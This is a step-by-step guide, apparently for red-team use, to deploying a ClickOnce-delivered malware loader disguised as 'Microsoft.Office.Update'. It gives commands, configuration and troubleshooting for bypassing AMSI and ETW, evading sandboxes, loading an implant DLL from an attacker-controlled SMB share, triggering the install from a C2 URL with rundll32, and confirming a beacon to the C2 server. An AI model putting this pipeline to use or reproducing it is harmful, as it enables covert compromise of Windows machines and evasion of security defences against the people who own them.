# ClickOnce Staged Delivery — Deployment Guide

End-to-end workflow for building and deploying the ClickOnce staged loader.

**Kill chain**: Click URL → ClickOnce install (dfsvc.exe) → .NET loader (AMSI/ETW bypass) → LoadLibrary from SMB (no disk write) → DLL ctor → spawnto to dllhost → beacon to C2.

---

## Prerequisites

### Infrastructure

| Component | Role | Ports |
|-----------|------|-------|
| C2 server (Linux) | HTTPS listener + Samba share + HTTP file server | 443, 445, 8080 |
| Windows target | Build host (MSBuild .NET 4.8) + test target | RDP 3389 |
| S3 bucket | Artifact transfer between build host and C2 | — |

### Software on C2

- ScrapCode C2 server running on port 443
- Samba (`smbd`) serving `/srv/smb/share` on port 445
- Python 3 for the threaded HTTP server on port 8080
- AWS CLI (for S3 sync, if IAM role permits)

### Software on Windows

- .NET Framework 4.8 (pre-installed on Server 2019+)
- MSBuild: `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe`
- AWS CLI (for S3 upload)

---

## Step 1: Build the Implant DLL

On the build server (Linux), compile the implant DLL:

```bash
cd /path/to/scrapcode
cargo build --release --lib -p implant
```

The output DLL is at `target/release/svcutil.dll` (or whatever proxy name is configured).

---

## Step 2: Deploy DLL to Samba Share

Copy the DLL to the Samba share directory:

```bash
cp target/release/svcutil.dll /srv/smb/share/svcutil.dll
chown nobody:nobody /srv/smb/share/svcutil.dll
chmod 755 /srv/smb/share/svcutil.dll
```

**CRITICAL**: The DLL MUST have execute permissions (`chmod 755`). Without `+x`, Windows `LoadLibraryA` cannot create a `SEC_IMAGE` section from the SMB file and fails with ERROR_ACCESS_DENIED (error 5). This is because Samba maps the Unix execute bit to the `FILE_EXECUTE` access right that `NtCreateSection(SEC_IMAGE)` requires.

### Samba Configuration

`/etc/samba/smb.conf`:

```ini
[global]
map to guest = Bad User
server signing = auto
ntlm auth = ntlmv1-permitted
server min protocol = SMB2

[share]
path = /srv/smb/share
guest ok = yes
read only = yes
force user = nobody
browseable = yes
```

Restart after changes: `systemctl restart smbd`

---

## Step 3: Build the ClickOnce Package

Upload the build script to S3, then run it on the Windows build host.

### Build Script (`build_msbuild.ps1`)

The script does:
1. Writes `Loader.cs` — the .NET staged loader with AMSI HW breakpoint bypass, ETW patch, and LoadLibrary from SMB
2. Writes a `.csproj` with ClickOnce publish settings
3. Runs MSBuild to compile and generate ClickOnce manifests
4. Uploads the publish output to S3

Key `.csproj` settings:

```xml
<Platform>x64</Platform>
<PlatformTarget>x64</PlatformTarget>
<OutputType>WinExe</OutputType>
<TargetFrameworkVersion>v4.8</TargetFrameworkVersion>
<AllowUnsafeBlocks>true</AllowUnsafeBlocks>
<Prefer32Bit>false</Prefer32Bit>
<GenerateManifests>true</GenerateManifests>
<SignManifests>false</SignManifests>
<Install>false</Install>
<MapFileExtensions>false</MapFileExtensions>
```

MSBuild command:

```
MSBuild.exe project.csproj /t:Publish /p:Configuration=Release /p:Platform=x64 /p:PlatformTarget=x64 /p:PublishDir="output\publish\"
```

**CRITICAL**: Both `<PlatformTarget>x64</PlatformTarget>` in the csproj AND `/p:Platform=x64 /p:PlatformTarget=x64` on the command line are required. Old-style .csproj with MSBuild 4.0 ignores `<Prefer32Bit>false</Prefer32Bit>` alone — it defaults to `anycpu32bitpreferred`, which runs the EXE as 32-bit. The AMSI bypass uses x64 CONTEXT struct offsets (0xF8 for RIP, 0x350 for Dr0, 0x370 for Dr7) and will corrupt memory and crash (`0xc0000409`) if run as 32-bit.

### Loader.cs Key Components

The loader source contains:
- **AMSI bypass**: Hardware breakpoint on `AmsiScanBuffer` via VEH + debug registers (Dr0/Dr7). Sets Dr0 to AmsiScanBuffer address, VEH handler intercepts the single-step exception, sets RAX to `0x80070057` (E_INVALIDARG), and returns execution to the caller.
- **ETW patch**: Overwrites `EtwEventWrite` in ntdll with `xor eax,eax; ret` to suppress .NET CLR telemetry.
- **Environment check**: ProcessorCount >= 2, TotalPhysicalMemory >= 2GB (anti-sandbox).
- **DLL loading**: Resolves `LoadLibraryA` via `GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA")` and calls it with the SMB UNC path stored as a char array (not a string literal).
- **Decoy**: Shows a fake .NET Framework error MessageBox after loading.

### Customization

Update these values in `Loader.cs`:
- **SMB path**: The char array at `new char[] { '\\','\\','1','0','0',... }` — must match the C2's Tailscale/internal IP and share path
- **Assembly attributes**: `AssemblyTitle`, `AssemblyCompany`, `AssemblyProduct`
- **Decoy message**: The MessageBox text

---

## Step 4: Deploy ClickOnce to HTTP Server

### Option A: S3 Transfer (if C2 has S3 access)

```bash
# On C2
aws s3 sync s3://BUCKET/clickonce_v3/ /tmp/clickonce_host/ --region us-east-1
```

### Option B: Base64 via SSM (if C2 has no S3 access)

Encode files locally and deploy via SSM commands (files are small: ~11KB EXE, ~3KB manifest, ~2KB deployment manifest).

### Option C: Direct Transfer

SCP or rsync from the build host to the C2.

### Output Directory Structure

```
/tmp/clickonce_host/
├── Microsoft.Office.Update.application          (deployment manifest)
└── Application Files/
    └── Microsoft.Office.Update_1_0_0_0/
        ├── Microsoft.Office.Update.exe           (compiled .NET loader)
        └── Microsoft.Office.Update.exe.manifest  (application manifest)
```

---

## Step 5: Start the HTTP Server

The HTTP server MUST be threaded — ClickOnce makes concurrent requests that will deadlock a single-threaded server.

```python
# /tmp/clickonce_server.py
import http.server
import socketserver
import os

class ClickOnceHandler(http.server.SimpleHTTPRequestHandler):
    extensions_map = {
        '': 'application/octet-stream',
        '.application': 'application/x-ms-application',
        '.manifest': 'application/x-ms-manifest',
        '.exe': 'application/octet-stream',
    }
    def end_headers(self):
        self.send_header('Access-Control-Allow-Origin', '*')
        super().end_headers()

class ThreadedHTTPServer(socketserver.ThreadingMixIn, socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True

os.chdir('/tmp/clickonce_host')
with ThreadedHTTPServer(('0.0.0.0', 8080), ClickOnceHandler) as httpd:
    print('Serving ClickOnce on port 8080 (threaded)')
    httpd.serve_forever()
```

Launch:

```bash
nohup python3 /tmp/clickonce_server.py > /tmp/clickonce_http.log 2>&1 &
```

Verify: `ss -tlnp | grep 8080`

---

## Step 6: Trigger ClickOnce on Target

### From Browser

Navigate to: `http://<C2_IP>:8080/Microsoft.Office.Update.application`

### From Command Line

```
rundll32.exe dfshim.dll,ShOpenVerbApplication http://<C2_IP>:8080/Microsoft.Office.Update.application
```

### Cache Clearing (between deployments)

```powershell
rundll32 %windir%\system32\dfshim.dll,CleanOnlineAppCache
Remove-Item "$env:LOCALAPPDATA\Apps\2.0" -Recurse -Force -ErrorAction SilentlyContinue
```

---

## Verification

### On the Windows Target

```powershell
# Check for dllhost beacon
Get-Process dllhost | Where-Object { $_.StartTime -gt (Get-Date).AddMinutes(-5) } | Select-Object Id,StartTime

# Check for C2 connections
Get-NetTCPConnection -RemoteAddress <C2_IP> | Select-Object OwningProcess,RemotePort,State
```

Expected: `dllhost.exe` with ESTABLISHED connection to C2 on port 443.

### On the C2 Server

```bash
# Check active beacon connections
ss -tnp | grep 443

# Check HTTP download log
tail -20 /tmp/clickonce_http.log
```

Expected: ESTABLISHED connection from the target IP, owned by the `server` process. HTTP log shows 200 responses for the `.application`, `.manifest`, and `.exe` files.

---

## Troubleshooting

### LoadLibrary returns error 5 (ERROR_ACCESS_DENIED)

The DLL on the Samba share lacks execute permissions. Fix: `chmod 755 /srv/smb/share/svcutil.dll`

### LoadLibrary returns error 1272 (ERROR_LOGON_NOT_GRANTED)

Windows Server 2019+ blocks **insecure guest logon** to SMB shares by default. When the interactive user (e.g., Administrator) accesses a Samba share with `guest ok = yes`, Windows tries to authenticate → Samba maps the unknown user to guest → Windows blocks the guest fallback.

Error message from `File.ReadAllBytes`: *"You can't access this shared folder because your organization's security policies block unauthenticated guest access."*

**Fix (in the loader code):** Call `WNetAddConnection2A` from `mpr.dll` to explicitly establish a guest SMB connection before `LoadLibraryA`. This is already implemented in the loader — the `ConnectShare()` method handles this. No credentials are stored; it's an empty-password guest connect.

**Why SYSTEM works but interactive users don't:** SYSTEM uses the machine account for SMB, which authenticates differently than user accounts. User accounts trigger the insecure guest logon check; SYSTEM does not.

**Alternative fix (target registry):** Enable insecure guest logon system-wide:
```
reg add "HKLM\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters" /v AllowInsecureGuestAuth /t REG_DWORD /d 1 /f
```
Not recommended — changes target machine security posture. The `WNetAddConnection2A` approach is cleaner.

### EXE crashes with 0xc0000409 (stack buffer overrun)

The EXE is running as 32-bit. Verify assembly architecture:

```powershell
[System.Reflection.AssemblyName]::GetAssemblyName("path\to\exe").ProcessorArchitecture
```

Must show `Amd64`. If it shows `MSIL` or `X86`, the MSBuild platform targeting is wrong. Ensure both `.csproj` and command-line specify `x64`.

### ClickOnce downloads hang at 0 bytes

The HTTP server is single-threaded. Use the `ThreadedHTTPServer` class shown above.

### ClickOnce shows RefDefValidation error

Manifest identity mismatch. Use MSBuild's native `/t:Publish` pipeline (not `mage.exe`) — MSBuild generates correct manifest identities automatically.

### ClickOnce trust dialog blocks automation

ClickOnce from HTTP (not HTTPS) sources shows an interactive trust dialog. This cannot be bypassed from Session 0 (SSM/SYSTEM). Options:
1. Run from an interactive RDP session (recommended for real engagements)
2. Use HTTPS with a valid certificate
3. Skip ClickOnce and deliver the EXE directly (download + execute)

### No debug log appears

The log path in the MSBuild version uses `Environment.GetFolderPath(SpecialFolder.Desktop)`. For SYSTEM accounts, this returns an empty string. For debugging, change the log path to a hardcoded location like `C:\Pentest\dbg.txt`.

### SMB connectivity works but LoadLibrary fails

Checklist (in order):
1. **DLL execute permission** — `chmod 755 /srv/smb/share/svcutil.dll` (Samba maps `+x` to `FILE_EXECUTE`)
2. **Insecure guest logon** — loader must call `WNetAddConnection2A` before `LoadLibraryA` (see error 1272 above)
3. **Samba config** — ensure `guest ok = yes`, `map to guest = Bad User`, `force user = nobody`
